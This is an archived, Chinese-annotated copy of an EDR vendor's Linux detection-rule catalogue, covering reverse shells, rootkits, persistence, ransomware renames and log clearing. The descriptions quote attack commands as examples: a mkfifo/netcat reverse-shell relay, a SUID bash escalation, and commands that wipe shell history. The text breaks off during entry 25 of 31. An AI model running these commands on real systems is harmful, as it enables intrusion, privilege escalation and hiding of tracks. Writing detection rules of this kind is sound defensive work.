# Rustinel 规则库 · Linux（31 条）

> 来源：https://rustinel.io/rules/
> 保存日期：2026-11-13
> 归类：`edr/rules`

Linux 共 31 条：Sigma 28 条，YARA 3 条。High 14、Medium 14、Low 2、Informational 1。没有 Critical。

目录页原文：

> The official, curated library of open-source endpoint detections for Rustinel, **Sigma** rules, **YARA** rules and **IOC** sets for Windows, Linux and macOS, every one mapped to MITRE ATT&CK and ready to load into the engine.

页面标注：120 detections，71 ATT&CK techniques，8 curated packs，3 platforms。页脚为 v1.9.1、Apache 2.0。

本文件保存的是 [https://rustinel.io/rules/](https://rustinel.io/rules/) 目录页上该平台的全部条目，不是每条规则详情页里的 Sigma/YARA 源码。目录页没有单独的「使用场景」栏。每条分成三块：

- **页面原文**：目录页上的说明，不改写。
- **说明**：这段原文的中文。
- **使用场景**：只整理原文已经写明的攻击情形、命中条件、前置条件和缺口。原文没写的不补。

## 目录

1. [Backdoor Account Creation (Duplicate UID 0)](#backdoor-account-creation-duplicate-uid-0) · Sigma · 高 · T1136.001
2. [Dynamic Linker Hijacking via ld.so.preload](#dynamic-linker-hijacking-via-ld-so-preload) · Sigma · 高 · T1574.006
3. [Kernel Module Load from Suspicious Path](#kernel-module-load-from-suspicious-path) · Sigma · 高 · T1014 T1547.006
4. [Linux Reverse Shell via /dev/tcp](#linux-reverse-shell-via-dev-tcp) · Sigma · 高 · T1059.004 T1105
5. [Linux Web Server Spawning Interactive Shell](#linux-web-server-spawning-interactive-shell) · Sigma · 高 · T1059.004 T1505.003
6. [Mass File Rename to Ransomware-Style Extension (Linux)](#mass-file-rename-to-ransomware-style-extension-linux) · Sigma · 高 · T1486
7. [Msfvenom Meterpreter Stager](#msfvenom-meterpreter-stager) · YARA · 高 · T1105
8. [Netcat or Socat Reverse Shell Execution](#netcat-or-socat-reverse-shell-execution) · Sigma · 高 · T1059.004 T1071
9. [Shell Running as Root Through a SUID Binary](#shell-running-as-root-through-a-suid-binary) · Sigma · 高 · T1548.001
10. [Sliver Implant](#sliver-implant) · YARA · 高 · T1219
11. [SSH authorized_keys Written](#ssh-authorized-keys-written) · Sigma · 高 · T1098.004
12. [SSH Daemon Configuration Tampering](#ssh-daemon-configuration-tampering) · Sigma · 高 · T1098.004 T1562.001
13. [Sudoers Configuration Tampering](#sudoers-configuration-tampering) · Sigma · 高 · T1548.003
14. [Webshell Written by Web-Server Process](#webshell-written-by-web-server-process) · Sigma · 高 · T1505.003
15. [Base64-Decode Piped to Shell](#base64-decode-piped-to-shell) · Sigma · 中 · T1027 T1059.004
16. [Cron Job Persistence](#cron-job-persistence) · Sigma · 中 · T1053.003
17. [DNS Query to Tunnel Service (Linux)](#dns-query-to-tunnel-service-linux) · Sigma · 中 · T1090 T1572
18. [Linux Download and Execute Piped to Shell](#linux-download-and-execute-piped-to-shell) · Sigma · 中 · T1059.004 T1105
19. [Outbound Network Connection from Shell Binary](#outbound-network-connection-from-shell-binary) · Sigma · 中 · T1059.004
20. [Security Service Stop (auditd / AppArmor / SELinux / EDR)](#security-service-stop-auditd-apparmor-selinux-edr) · Sigma · 中 · T1562.001
21. [Shell History Destroyed in Place](#shell-history-destroyed-in-place) · Sigma · 中 · T1070.003
22. [Shell History File Deleted](#shell-history-file-deleted) · Sigma · 中 · T1070.003
23. [Shell History File Renamed Away](#shell-history-file-renamed-away) · Sigma · 中 · T1070.003
24. [Shell Profile / RC File Persistence](#shell-profile-rc-file-persistence) · Sigma · 中 · T1546.004
25. [SUID/SGID Bit Added via chmod](#suid-sgid-bit-added-via-chmod) · Sigma · 中 · T1548.001
26. [System Log Clearing (journal and /var/log)](#system-log-clearing-journal-and-var-log) · Sigma · 中 · T1070.002
27. [Systemd Unit Persistence](#systemd-unit-persistence) · Sigma · 中 · T1543.002
28. [udev Rules Persistence](#udev-rules-persistence) · Sigma · 中 · T1547
29. [Execution from World-Writable / Temporary Directory (Hunting)](#execution-from-world-writable-temporary-directory-hunting) · Sigma · 低 · T1059.004
30. [XMRig Coinminer](#xmrig-coinminer) · YARA · 低 · T1496
31. [File Renamed to Ransomware-Style Extension (Linux)](#file-renamed-to-ransomware-style-extension-linux) · Sigma · 信息 · T1486

## 1. Backdoor Account Creation (Duplicate UID 0)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1136.001 |

### 页面原文

Detects useradd or usermod setting an account's UID to 0, a second root-equivalent account. The UID itself is required: `-o`/`--non-unique` only permits a duplicate UID and is routine for other values, so it never matches on its own. Nobody legitimately creates a duplicate UID-0 user; this is classic persistence after webserver or SSH compromise and the Linux parity for the macOS local-admin rule.

### 说明

检测 `useradd` 或 `usermod` 把账号的 UID 设成 0，也就是第二个等价于 root 的账号。必须出现 UID 本身：`-o` / `--non-unique` 只是允许重复 UID，对别的 UID 也很常见，单独出现不会命中。没有正当理由去创建第二个 UID 0 用户。这是 Web 服务器或 SSH 被攻破之后的典型持久化，也是 macOS「本地管理员」规则在 Linux 上的对应物。

### 使用场景

- 场景：Web 或 SSH 失陷后留下一个 UID 0 后门账号。
- 命中条件：命令行里真的把 UID 设为 0。
- 不覆盖：只出现 `-o` 或 `--non-unique`、UID 不是 0。

## 2. Dynamic Linker Hijacking via ld.so.preload

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1574.006 |

### 页面原文

Detects creation of /etc/ld.so.preload, which forces a shared object to be loaded into every dynamically linked process. This file does not exist by default and its creation is a strong, low-noise indicator of a userland rootkit or persistence mechanism.

### 说明

检测创建 `/etc/ld.so.preload`。这个文件会强迫每一个动态链接的进程加载指定的共享对象。它默认不存在，被创建是用户态 rootkit 或持久化的强信号，噪声低。

### 使用场景

- 场景：用户态 rootkit，或让后续每个动态链接进程都加载攻击者的 so。
- 命中条件：该文件被创建。
- 不覆盖：原文只写了创建，没有写对已有文件的修改；也看不见链接器是否真的加载了那个 so。

## 3. Kernel Module Load from Suspicious Path

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1014 T1547.006 |

### 页面原文

Detects a kernel module loaded from a world-writable or user-owned path (/tmp, /dev/shm, /var/tmp, /home). This is the highest-impact Linux persistence - rootkit installation (Diamorphine descendants, cryptomining rootkits) - with a cheap, low-false-positive signal on servers. `insmod` takes a file path, so any such path on its command line is the signal. `modprobe` normally takes a module name, so it only matches when it is handed a `.ko` file in one of those paths, or a configuration file there via `-C` / `--config`, which redirects the module aliases and install commands it runs.

### 说明

检测从全局可写或用户拥有的路径加载内核模块，路径包括 `/tmp`、`/dev/shm`、`/var/tmp`、`/home`。这是影响最大的一类 Linux 持久化，也就是安装 rootkit（Diamorphine 一系、挖矿 rootkit），在服务器上信号便宜、误报低。`insmod` 收的是文件路径，命令行上出现这类路径就是信号。`modprobe` 通常收的是模块名，所以只有两种情况才匹配：交给它这些路径下的 `.ko`，或者用 `-C` / `--config` 指向那里的配置文件，从而改掉它要执行的模块别名和 install 命令。

### 使用场景

- 场景：从可写目录安装内核模块或 rootkit。
- 命中条件：`insmod` 的路径落在上述目录；或 `modprobe` 拿到这些目录里的 `.ko`，或 `-C` / `--config` 指向那里。
- 不覆盖：`modprobe` 只写正常模块名。这是命令行证据，不是内核的模块加载事件。

## 4. Linux Reverse Shell via /dev/tcp

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1105 |

### 页面原文

Detects shell command lines that use the /dev/tcp pseudo-device for an interactive reverse shell. /dev/tcp is a feature of bash and ksh93, not of dash, busybox ash or zsh, so only those shells are matched; a reverse shell launched through `sh -c` is still caught on the bash process it starts. This is a high-confidence post-exploitation technique and is suitable for the Essential Linux tier when command-line telemetry is available.

### 说明

检测用 `/dev/tcp` 伪设备做交互式反弹 shell 的 shell 命令行。`/dev/tcp` 是 bash 和 ksh93 的功能，不是 dash、busybox ash 或 zsh 的，所以只匹配这些 shell。经 `sh -c` 拉起的反弹 shell，仍会打在它启动的那个 bash 进程上。这是高置信的后渗透技术；有命令行遥测时，适合放进 Essential Linux 层。

### 使用场景

- 场景：bash 或 ksh93 上的交互式反弹 shell。
- 命中条件：命令行使用 `/dev/tcp`，且进程是 bash 或 ksh93。`sh -c` 拉起的，打在随后的 bash 上。
- 依赖：命令行遥测。
- 不覆盖：dash、busybox ash、zsh。原文把这条限定为交互式反弹 shell。

## 5. Linux Web Server Spawning Interactive Shell

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1505.003 |

### 页面原文

Detects web server or application runtime processes spawning command shells. This parent-child relationship is a strong signal of web shell execution, exploitation of a web-facing service, or malicious post-exploitation.

### 说明

检测 Web 服务器或应用运行时进程拉起命令 shell。这种父子关系是 Webshell 被执行、面向公网的服务被利用，或恶意后渗透的强信号。

### 使用场景

- 场景：Webshell 执行，或 Web 服务被利用后拉起 shell。
- 命中条件：Web / 应用运行时进程派生出命令 shell。
- 说明：原文这一条没有列出进程名。具体进程名写在「Web 进程写入 Webshell」那一条里。

## 6. Mass File Rename to Ransomware-Style Extension (Linux)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1486 |

### 页面原文

Detects one process renaming at least 50 files to a ransomware-style extension within a minute, the signature of file-encrypting ransomware stamping its extension on victim files. A single rename or a handful (an encryption utility, a backup job) stays below the threshold. Correlates the matches of "File Renamed to Ransomware-Style Extension (Linux)" per process ID. Raise or lower the threshold to tune; ransomware that renames to a random or unlisted extension is not seen.

### 说明

检测一个进程在一分钟内把至少 50 个文件重命名成勒索软件风格的扩展名。这是加密型勒索软件给受害者文件打扩展名的特征。一次或少量重命名（加密工具、备份作业）低于阈值。它按进程 ID 关联「File Renamed to Ransomware-Style Extension (Linux)」的命中。阈值可以调高或调低。改成随机扩展名，或改成名单里没有的扩展名的勒索软件，看不见。

### 使用场景

- 场景：勒索软件批量盖扩展名。
- 命中条件：同一进程、一分钟内、至少 50 次，且基规则已经命中。
- 依赖：必须和 Informational 基规则一起加载。
- 不覆盖：不到 50 次；扩展名不在名单里或是随机的。

## 7. Msfvenom Meterpreter Stager

| 项 | 内容 |
|----|------|
| 引擎 | YARA |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1105 |

### 页面原文

Detects Metasploit / Mettle (Linux Meterpreter) stage markers in ELF images: a payload-identity string together with a Meterpreter channel or stdapi command string. Static match only; it shows a Meterpreter-style payload is on disk, not that it was run.

### 说明

在 ELF 映像里检测 Metasploit / Mettle（Linux Meterpreter）的阶段标记：一段载荷身份字符串，加上 Meterpreter 通道或 stdapi 命令字符串。只做静态匹配。它表明磁盘上有 Meterpreter 风格的载荷，不表明已经运行。

### 使用场景

- 场景：磁盘上的 Linux Meterpreter / Mettle 阶段。
- 命中条件：YARA 在 ELF 里同时看到身份字符串和通道或 stdapi 字符串。
- 不覆盖：不证明进程已经执行。没有这些字符串的样本不匹配。

## 8. Netcat or Socat Reverse Shell Execution

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1071 |

### 页面原文

Detects netcat or socat invoked with an execute flag, the classic pattern for a reverse or bind shell (nc -e / --exec, socat EXEC: / SYSTEM:), and the named-pipe relay used with netcat builds that have no -e flag (OpenBSD nc, the default on Debian and Ubuntu): mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc host port > /tmp/f. In that form nc's own command line is innocuous, so the relay is matched on the shell that runs the pipeline. Together with the existing /dev/tcp rule this closes the dominant Linux reverse-shell primitives after initial access. Note: on Linux CommandLine is best-effort /proc enrichment; the execute-flag selections below require it, so a very short-lived nc/socat may instead be caught only by its network-channel counterpart rule.

### 说明

检测带执行开关调用的 netcat 或 socat，也就是反弹或绑定 shell 的经典写法（`nc -e` / `--exec`，`socat EXEC:` / `SYSTEM:`），以及没有 `-e` 的 netcat 所用的命名管道中继。OpenBSD nc 是 Debian 和 Ubuntu 的默认，没有 `-e`。中继形态是 `mkfifo /tmp/f; cat /tmp/f | sh -i 2>&1 | nc host port > /tmp/f`。这种写法里 nc 自己的命令行是无害的，所以匹配的是跑这条管道的 shell。它和已有的 `/dev/tcp` 规则一起，覆盖初始访问之后主要的 Linux 反弹 shell 原语。Linux 上 `CommandLine` 是尽力而为的 `/proc` 富化；执行开关这些选择依赖命令行，所以寿命极短的 nc/socat 可能只被网络侧的对应规则接住。

### 使用场景

- 场景：nc/socat 反弹或绑定 shell，以及没有 `-e` 时的 mkfifo 中继。
- 命中条件：nc/socat 命令行带执行开关；或者 shell 命令行是上述命名管道中继。
- 依赖：执行开关依赖 `/proc` 命令行。命令行竞赛失败时，可能只剩网络侧规则。
- 不覆盖：nc 自己那条不含 `-e`、也不在 shell 管道里的命令行。

## 9. Shell Running as Root Through a SUID Binary

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1548.001 |

### 页面原文

Detects a shell started with an effective UID of 0 while its real UID is not root. That combination only arises when a set-uid-root shell copy (the classic `cp /bin/bash /tmp/x; chmod u+s /tmp/x; /tmp/x -p`) is executed by an unprivileged user, or when a vulnerable set-uid binary hands over a root shell. It is the execution half of the SUID persistence/escalation pair whose creation half is the `chmod +s` rule. Ordinary `sudo` and `su` set the real UID to root as well, so they do not match. Requires the credential fields Rustinel populates from v1.6.0.

### 说明

检测 effective UID 为 0、而 real UID 不是 root 的 shell。这种组合只出现在两种情况：非特权用户执行了一份 setuid-root 的 shell 副本（经典写法是 `cp /bin/bash /tmp/x; chmod u+s /tmp/x; /tmp/x -p`），或者一个有漏洞的 setuid 二进制交出了 root shell。它是 SUID 持久化/提权这一对里的执行一半，创建一半是 `chmod +s` 那条规则。普通的 `sudo` 和 `su` 会把 real UID 也设成 root，所以不匹配。依赖 Rustinel 从 v1.6.0 起填充的凭据字段。

### 使用场景

- 场景：非 root 用户通过 SUID shell 拿到 euid 0，或 setuid 程序交出 root shell。
- 命中条件：shell 的 effective UID 是 0，real UID 不是 root。
- 依赖：v1.6.0 起的凭据字段。
- 不覆盖：`sudo` 和 `su`（它们会把 real UID 也改成 root）。

## 10. Sliver Implant

| 项 | 内容 |
|----|------|
| 引擎 | YARA |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1219 |

### 页面原文

Detects Sliver C2 implant artifacts (sliverpb protobuf package, RPC and transport markers) in Linux ELF images. Requires a package marker plus an RPC/message marker. Static match only: packed or garble-obfuscated Go implants will not match.

### 说明

在 Linux ELF 映像里检测 Sliver C2 植入体痕迹：sliverpb protobuf 包，加上 RPC 和传输标记。需要包标记，再加一个 RPC 或消息标记。只做静态匹配。加壳的，或用 garble 混淆的 Go 植入体，不会匹配。

### 使用场景

- 场景：磁盘上未加壳的 Sliver ELF。
- 命中条件：YARA 同时看到包标记和 RPC/消息标记。
- 不覆盖：加壳或 garble。不证明已经运行。

## 11. SSH authorized_keys Written

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1098.004 |

### 页面原文

Detects a write to an SSH authorized_keys file, a common persistence and remote-access technique that lets an attacker log in with their own key. Rustinel reports a create, a rename onto the file, and an open for write (`O_WRONLY`, `O_RDWR`, `O_TRUNC`, `O_APPEND`) on `file_event`, so an in-place `echo key >> authorized_keys` is observed as well as a rewritten file.

### 说明

检测对 SSH `authorized_keys` 文件的写入。这是常见的持久化和远程访问手法，攻击者可以用自己的密钥登录。Rustinel 会报告：创建、重命名到这个文件之上，以及 `file_event` 上的写打开（`O_WRONLY`、`O_RDWR`、`O_TRUNC`、`O_APPEND`）。因此原地 `echo key >> authorized_keys` 和整文件重写都能看见。

### 使用场景

- 场景：写入 SSH 公钥，留下可登录的钥匙。
- 命中条件：创建、覆盖式重命名，或带写标志的 open。
- 覆盖：追加（`>>`）和重写都在内。
- 原文没有写排除包管理器或 `ssh-copy-id`。

## 12. SSH Daemon Configuration Tampering

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1098.004 T1562.001 |

### 页面原文

Detects a write to OpenSSH daemon configuration files by anything other than a package manager. Attackers modify sshd_config or drop-ins to weaken authentication, enable root login, or keep remote access after compromising a Linux host.

### 说明

检测包管理器以外的任何写入 OpenSSH 守护进程配置。攻击者改 `sshd_config` 或 drop-in，用来削弱认证、打开 root 登录，或在攻破主机后保留远程访问。

### 使用场景

- 场景：篡改 sshd，放宽登录或保住远程入口。
- 命中条件：非包管理器写入 sshd 配置或 drop-in。
- 不覆盖：包管理器的写入。

## 13. Sudoers Configuration Tampering

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1548.003 |

### 页面原文

Detects a write to /etc/sudoers or a drop-in file under /etc/sudoers.d/ by anything other than a package manager, used by attackers to grant passwordless or unauthorized privilege escalation.

### 说明

检测包管理器以外的任何写入 `/etc/sudoers`，或 `/etc/sudoers.d/` 下的 drop-in。攻击者用来授予免密或不被授权的提权。

### 使用场景

- 场景：改 sudoers，取得免密或额外提权。
- 命中条件：非包管理器写入 sudoers 或 sudoers.d。
- 不覆盖：包管理器的写入。

## 14. Webshell Written by Web-Server Process

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1505.003 |

### 页面原文

Detects a web-server or application-server process (nginx, apache, httpd, php-fpm, php, tomcat, java) writing a server-side script file (.php, .jsp, .war and friends). Webshells remain the number-one Linux initial-access persistence after an exploited web application; this is drop-time detection complementing the use-time "web server spawns shell" rule.

### 说明

检测 Web 服务器或应用服务器进程写入服务端脚本。进程包括 nginx、apache、httpd、php-fpm、php、tomcat、java；文件包括 `.php`、`.jsp`、`.war` 一类。Web 应用被利用之后，Webshell 仍是 Linux 上最常见的初始访问持久化。这是落地时的检测，和「Web 服务器拉起 shell」那条使用时的检测互补。

### 使用场景

- 场景：被攻破的 Web 进程把 webshell 写到磁盘。
- 命中条件：上述进程写入服务端脚本扩展名。
- 不覆盖：不是这些进程写的文件；也不表示脚本已经被请求执行。

## 15. Base64-Decode Piped to Shell

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1027 T1059.004 |

### 页面原文

Detects a command line that base64-decodes content and pipes the result straight into a shell, the standard obfuscation wrapper of cryptominer droppers and botnet installers (Kinsing, TeamTNT lineage). Complements the download-pipe-shell rule.

### 说明

检测把内容做 base64 解码后直接管道送进 shell 的命令行。这是挖矿投递器和僵尸网络安装器（Kinsing、TeamTNT 一系）的标准混淆包装。它和「下载并管道进 shell」那条互补。

### 使用场景

- 场景：安装脚本把 base64 载荷解码后立刻交给 shell。
- 命中条件：命令行里解码并且管道进入 shell。
- 不覆盖：只解码、不送进 shell。

## 16. Cron Job Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1053.003 |

### 页面原文

Detects creation of cron entries in system cron directories or user crontab spools, a classic scheduled-task persistence mechanism. Package installs also drop cron files, so intended for the Advanced tier with tuning.

### 说明

检测在系统 cron 目录或用户 crontab 池里创建 cron 条目。这是经典的计划任务持久化。软件包安装也会放下 cron 文件，所以这条打算放在 Advanced 层，并需要调优。

### 使用场景

- 场景：用 cron 做持久化。
- 命中条件：系统 cron 目录或用户 crontab 池里出现新条目。
- 噪声：装包也会写 cron。原文定为 Advanced，要调优，不适合不筛选就当高置信告警。

## 17. DNS Query to Tunnel Service (Linux)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1090 T1572 |

### 页面原文

Detects a DNS lookup for a public tunnelling or reverse-proxy service (ngrok, Cloudflare quick tunnels, serveo, localtunnel, pinggy, bore). These services publish an internal host or a reverse shell under a throwaway public name and are a common way to expose C2, exfiltrate data or reach a foothold through a firewall. The query shows the name was resolved, not that traffic followed; developers legitimately use these services, so scope the rule to hosts where that is not expected.

### 说明

检测对公共隧道或反向代理服务的 DNS 查询。名字包括 ngrok、Cloudflare quick tunnel、serveo、localtunnel、pinggy、bore。这些服务用一次性公共名字把内部主机或反弹 shell 公布出去，常用来暴露 C2、把数据传出去，或穿过防火墙碰到已有据点。查询只说明这个名字被解析了，不说明后面真有流量。开发者会合法使用这些服务，所以应把规则限定在不该出现它们的主机上。

### 使用场景

- 场景：用公共隧道服务做 C2、外传或把内网主机暴露出去。
- 命中条件：DNS 查询打到上述服务的名字。
- 不覆盖：不证明解析之后有连接。开发者机器上会合法出现，需要按主机收窄。

## 18. Linux Download and Execute Piped to Shell

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1105 |

### 页面原文

Detects shell command lines that fetch remote content with curl or wget and pipe it directly into an interpreter. This is common in malware staging and opportunistic Linux server compromise, but also appears in legitimate installer one-liners, so it belongs in Advanced.

### 说明

检测 shell 命令行用 curl 或 wget 取回远程内容，并直接管道进解释器。恶意软件落地和机会主义的服务器入侵里很常见，但合法的安装一行命令也是这样，所以放在 Advanced。

### 使用场景

- 场景：下载后立刻执行，常见于投递和批量入侵。
- 命中条件：curl 或 wget 的输出被管道送进解释器。
- 噪声：合法安装脚本同样命中。原文定为 Advanced。

## 19. Outbound Network Connection from Shell Binary

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1059.004 |

### 页面原文

Detects an outbound connection initiated by a shell binary (bash, sh, dash, zsh, ksh) to a public address. This is the enrichment-race safety net: a reverse shell whose /proc/<pid>/cmdline read loses the race is invisible to the command-line reverse-shell rules, but its socket is not. Requires Initiated=true so accepted connections (reported on rustinel 1.6.0+ with the fexit tier) cannot match. The event proves only that a shell process opened a connection to a non-private, non-reserved destination; it does not prove the protocol, any data transfer, or command and control. Linux drops refused connects and IPv4 loopback / ::1 in the kernel, so failed attempts are not seen. Add legitimate public endpoints to the non-public filter as tuning.

### 说明

检测 shell 二进制向公网地址发起的出站连接。shell 包括 bash、sh、dash、zsh、ksh。这是富化竞赛的安全网：反弹 shell 若在读 `/proc/<pid>/cmdline` 时输了竞赛，命令行规则看不见它，套接字还在。要求 `Initiated=true`，这样 rustinel 1.6.0 起由 fexit 层上报的 accepted connection 不能匹配。事件只证明一个 shell 进程向非私有、非保留地址打开了连接，不证明协议、有没有传输数据，也不证明是 C2。Linux 在内核里丢掉被拒绝的 connect，以及 IPv4 回环和 `::1`，失败尝试看不见。合法的公网端点应加进「非公网」过滤里做调优。

### 使用场景

- 场景：shell 自己向外连，用来兜住命令行没采到的反弹 shell。
- 命中条件：上述 shell 向公网地址发起连接，且 `Initiated=true`。
- 依赖：原文写 1.6.0 起 fexit 会上报 accepted connection，本条用 `Initiated=true` 把它们排除。
- 不覆盖：不证明协议、传输或 C2。被拒绝的连接、IPv4 回环和 `::1` 在内核里被丢掉。

## 20. Security Service Stop (auditd / AppArmor / SELinux / EDR)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1562.001 |

### 页面原文

Detects stopping, disabling or masking of a Linux security service via systemctl (auditd, apparmor, and common EDR agents), or disabling SELinux enforcement via setenforce 0. This is the first move of TeamTNT-style cloud and cryptomining intrusions. The service list is the tuning surface, mirroring the Windows security-service-stop rule.

### 说明

检测用 systemctl 停止、禁用或 mask Linux 安全服务（auditd、apparmor，以及常见 EDR agent），或用 `setenforce 0` 关掉 SELinux 强制。这是 TeamTNT 风格云主机和挖矿入侵的第一步。服务列表就是调优面，对应 Windows 那条「停掉安全服务」的规则。

### 使用场景

- 场景：入侵开头先关掉审计、强制访问控制或 EDR。
- 命中条件：systemctl 停止/禁用/mask 名单内服务，或 `setenforce 0`。
- 调优：名单外的安全产品要自己加。

## 21. Shell History Destroyed in Place

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.003 |

### 页面原文

Detects a history file being emptied or overwritten in place rather than deleted - `shred ~/.bash_history`, `truncate -s 0 ~/.zsh_history`, `cat /dev/null > ~/.bash_history`, or symlinking the history file at /dev/null so nothing is ever written again. None of these produce a delete or a rename, and the resulting write is indistinguishable from a normal shell saving its history, so the command line is the only place this behaviour is visible. Companion to the delete (6df6fcdc-e5e5-413b-aabe-ec3d51d6bfeb) and rename (55e6e499-c8d5-4d12-8e03-dd56f113d2a0) rules. Known gap: the history file has to appear literally on the command line, so indirection through a variable (`truncate -s 0 "$HISTFILE"`) is not matched.

### 说明

检测历史文件被原地清空或覆盖，而不是被删除。例子包括 `shred ~/.bash_history`、`truncate -s 0 ~/.zsh_history`、`cat /dev/null > ~/.bash_history`，以及把历史文件符号链接到 `/dev/null`，让以后什么都写不进去。这些动作不产生删除，也不产生重命名；写出来的内容同 shell 正常保存历史无法区分，所以只有命令行能看见。它配套删除规则 `6df6fcdc-e5e5-413b-aabe-ec3d51d6bfeb` 和重命名规则 `55e6e499-c8d5-4d12-8e03-dd56f113d2a0`。已知缺口：历史文件名必须字面出现在命令行上，经变量间接引用（`truncate -s 0 "$HISTFILE"`）不匹配。

### 使用场景

- 场景：清掉 shell 历史，但不删除文件。
- 命中条件：命令行字面包含历史文件，并且是 shred、truncate、重定向清空或链到 `/dev/null`。
- 不覆盖：`truncate -s 0 "$HISTFILE"` 这类变量间接引用。文件事件本身区分不出这和正常保存历史。

## 22. Shell History File Deleted

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.003 |

### 页面原文

Detects deletion of a shell history file (.bash_history, .zsh_history and friends) - an almost-universal attacker hygiene step and a cheap post-compromise tripwire. This rule is deliberately scoped to `file_delete`. Rustinel reports an O_APPEND/O_TRUNC open as a Modify on the generic `file_event` channel, which every interactive shell produces when it saves history on exit, so a `file_event` rule on the same filenames fires on normal shell use and says nothing about tampering. A delete is not a member of `file_event`, which is why the previous shape of this rule could never see the behaviour it named. Companion rules cover the two other ways a history file goes away without a delete: renaming it out of place (55e6e499-c8d5-4d12-8e03-dd56f113d2a0) and destroying its contents in place (d16b52ef-8048-4edd-aafc-50a5a5c3c889).

### 说明

检测删除 shell 历史文件（`.bash_history`、`.zsh_history` 一类）。这几乎是攻击者都会做的卫生步骤，也是便宜的失陷后绊线。规则故意限定在 `file_delete`。Rustinel 把 `O_APPEND` / `O_TRUNC` 打开报成通用 `file_event` 上的 Modify，每个交互式 shell 退出保存历史都会产生，所以同一批文件名上的 `file_event` 规则会在正常使用时响，说明不了篡改。删除不是 `file_event` 的成员，这就是这条规则以前的写法永远看不见它所要抓的行为的原因。另外两种不经删除让历史消失的方式，由配套规则覆盖：移走（`55e6e499-c8d5-4d12-8e03-dd56f113d2a0`）和原地摧毁内容（`d16b52ef-8048-4edd-aafc-50a5a5c3c889`）。

### 使用场景

- 场景：删除 shell 历史文件，作为失陷后的绊线。
- 命中条件：`file_delete` 删除 `.bash_history`、`.zsh_history` 一类文件。
- 不要改挂到 `file_event`：shell 正常退出保存历史就是 Modify，会在日常使用时响，而且仍然看不见删除。

## 23. Shell History File Renamed Away

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1070.003 |

### 页面原文

Detects a shell history file being renamed out of place - `mv ~/.bash_history /tmp/x`, or moving it aside before dropping a sanitized replacement. Matching is on `SourceFilename`, the pre-rename name, so this fires only when a history file is the thing being moved. The direction matters: zsh with HIST_SAVE_BY_COPY (the default) saves history by writing a temporary file and renaming it *onto* .zsh_history on every shell exit. That rename has a temporary as its source, so it does not match here - which is exactly the normal-use case the previous `file_event` rule alerted on.

### 说明

检测 shell 历史文件被移走，例如 `mv ~/.bash_history /tmp/x`，或先挪开再放一个洗过的替代文件。匹配字段是 `SourceFilename`，也就是重命名之前的名字，所以只有「被移动的那个文件是历史文件」才会响。方向重要：zsh 默认 `HIST_SAVE_BY_COPY`，每次 shell 退出都是先写临时文件，再重命名到 `.zsh_history` 上。那次重命名的源是临时文件，这里不匹配。这正是以前的 `file_event` 规则对正常使用告警的情况。

### 使用场景

- 场景：把历史文件挪走，或换上一份洗过的历史。
- 命中条件：重命名的源文件名是历史文件（`SourceFilename`）。
- 不覆盖：zsh 正常退出时「临时文件改名为 `.zsh_history`」。

## 24. Shell Profile / RC File Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1546.004 |

### 页面原文

Detects creation or replacement of shell initialization files (user rc files, /etc/profile.d drop-ins) used to execute attacker code at shell startup. Moderately noisy due to legitimate dotfile management, so intended for the Advanced tier.

### 说明

检测创建或替换 shell 初始化文件，包括用户 rc 和 `/etc/profile.d` 的 drop-in，用来在 shell 启动时执行攻击者的代码。合法的 dotfile 管理会带来中等噪声，所以打算放在 Advanced 层。

### 使用场景

- 场景：改 shell 启动文件，让下次开 shell 就执行代码。
- 命中条件：创建或替换用户 rc，或 `/etc/profile.d` 下的文件。
- 噪声：正常人管 dotfile 也会写这些路径。原文定为 Advanced。

## 25. SUID/SGID Bit Added via chmod

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
